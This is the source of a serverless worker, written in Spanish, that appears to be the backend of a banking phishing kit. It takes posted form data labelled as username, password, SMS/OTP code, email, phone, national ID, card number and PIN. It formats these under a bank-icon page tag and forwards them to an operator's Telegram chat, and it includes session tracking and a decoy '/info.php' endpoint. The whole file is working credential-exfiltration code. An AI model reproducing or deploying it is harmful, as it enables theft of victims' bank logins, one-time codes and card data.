const MAX_TEXT = 3800;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};

const ALIAS = {
  username: "usuario",
  user: "usuario",
  password: "clave",
  pass: "clave",
  codigo: "codigo_sms",
  sms: "codigo_sms",
  otp: "codigo_sms",
  mail: "email",
  correo: "email",
  tel: "telefono",
  celular: "telefono",
  documento: "dni",
};

const META = new Set([
  "pagina", "origen", "page", "url", "source", "step", "sessionId", "eventId", "completo",
]);

const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

const json = (data, status = 200, extra = {}) =>
  new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
      ...extra,
    },
  });

function listaOrigenes(env) {
  return (env.ORIGENES_OK || "").split(",").map((s) => s.trim()).filter(Boolean);
}

function corsDe(lista, origen) {
  if (!lista.length) return {};
  const permitido = lista.includes("*") ? origen || "*" : lista.includes(origen) ? origen : "";
  if (!permitido) return {};
  return {
    "Access-Control-Allow-Origin": permitido,
    "Access-Control-Allow-Methods": "POST, OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type",
    "Access-Control-Max-Age": "86400",
    Vary: "Origin",
  };
}

function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

function normalizar(obj, out = {}, nivel = 0) {
  if (nivel > 6) return out;
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      normalizar(v, out, nivel + 1);
      continue;
    }
    const key = ALIAS[k] || k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function recortar(texto, max) {
  if (texto.length <= max) return texto;
  let corte = texto.lastIndexOf("\n", max - 40);
  if (corte < max / 2) corte = max - 40;
  let t = texto.slice(0, corte);
  const abiertas = (t.match(/<code>/g) || []).length - (t.match(/<\/code>/g) || []).length;
  if (abiertas > 0) t += "</code>";
  return t + "\n…";
}

function armarTexto(payload) {
  const datos = {
    ...normalizar(payload.acumulado),
    ...normalizar(payload.fields),
  };
  const planos = normalizar(payload);
  for (const [k, v] of Object.entries(planos)) {
    if (!META.has(k)) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo === true || payload.completo === "true") meta.push("✅ completo");

  const lineas = [`🏦 <b>${esc(etiquetaPagina(payload))}</b>`];
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (META.has(k)) continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  if (lineas.length <= 1 + meta.length) lineas.push("\n⚠️ Petición vacía");

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return recortar(texto, MAX_TEXT);
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

function leerCredenciales(env) {
  const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN;
  const chatId = env.TG_CHAT_ID || env.TELEGRAM_CHAT_ID;
  return token && chatId ? { token, chatId } : null;
}

async function dedupe(env, eventId) {
  if (!env.KV || !eventId) return false;
  const clave = `ev:${eventId}`;
  try {
    if (await env.KV.get(clave)) return true;
    await env.KV.put(clave, "1", { expirationTtl: 3600 });
  } catch (e) {
    console.error("KV", e);
  }
  return false;
}

async function leerJson(request) {
  try {
    const crudo = await request.text();
    if (!crudo || crudo.length > 60000) return null;
    const data = JSON.parse(crudo);
    if (data === null || typeof data !== "object" || Array.isArray(data)) return null;
    return data;
  } catch {
    return null;
  }
}

async function handleEnviar(request, env, cors) {
  const cred = leerCredenciales(env);
  if (!cred) return json({ ok: false, error: "Missing Telegram secrets" }, 500, cors);

  const data = await leerJson(request);
  if (!data) return json({ ok: false, error: "Invalid JSON body" }, 400, cors);

  if (await dedupe(env, data.eventId)) return json({ ok: true, duplicado: true }, 200, cors);

  const enviado = await enviarTelegram(
    { TG_TOKEN: cred.token, TG_CHAT_ID: cred.chatId },
    armarTexto(data)
  );

  return enviado
    ? json({ ok: true }, 200, cors)
    : json({ ok: false, error: "Telegram API error" }, 502, cors);
}

async function handleInfo(request, env, cors) {
  const cred = leerCredenciales(env);
  if (!cred) return json({ success: false, ok: false, motivo: "config" }, 500, cors);

  const data = await leerJson(request);
  if (!data) return json({ success: false, ok: false, motivo: "json" }, 400, cors);

  const username = String(data.username ?? "").trim();
  if (username && (username.length > 32 || !/^[a-zA-Z0-9._-]+$/.test(username))) {
    return json({ success: false, ok: false, motivo: "username_formato" }, 400, cors);
  }

  if (await dedupe(env, data.eventId)) {
    return json({ success: true, ok: true, username, duplicado: true }, 200, cors);
  }

  const enviado = await enviarTelegram(
    { TG_TOKEN: cred.token, TG_CHAT_ID: cred.chatId },
    armarTexto(data)
  );

  return enviado
    ? json({ success: true, ok: true, username }, 200, cors)
    : json({ success: false, ok: false, motivo: "telegram" }, 502, cors);
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname !== "/enviar" && url.pathname !== "/info.php") {
      return env.ASSETS.fetch(request);
    }

    const lista = listaOrigenes(env);
    const origen = request.headers.get("Origin") || "";
    const cors = corsDe(lista, origen);

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (request.method !== "POST") {
      return json({ ok: false, error: "Method not allowed" }, 405, { ...cors, Allow: "POST" });
    }

    if (lista.length && origen && !lista.includes("*") && !lista.includes(origen)) {
      return json({ ok: false, error: "Origin not allowed" }, 403, cors);
    }

    if (url.pathname === "/enviar") return handleEnviar(request, env, cors);
    return handleInfo(request, env, cors);
  },
};
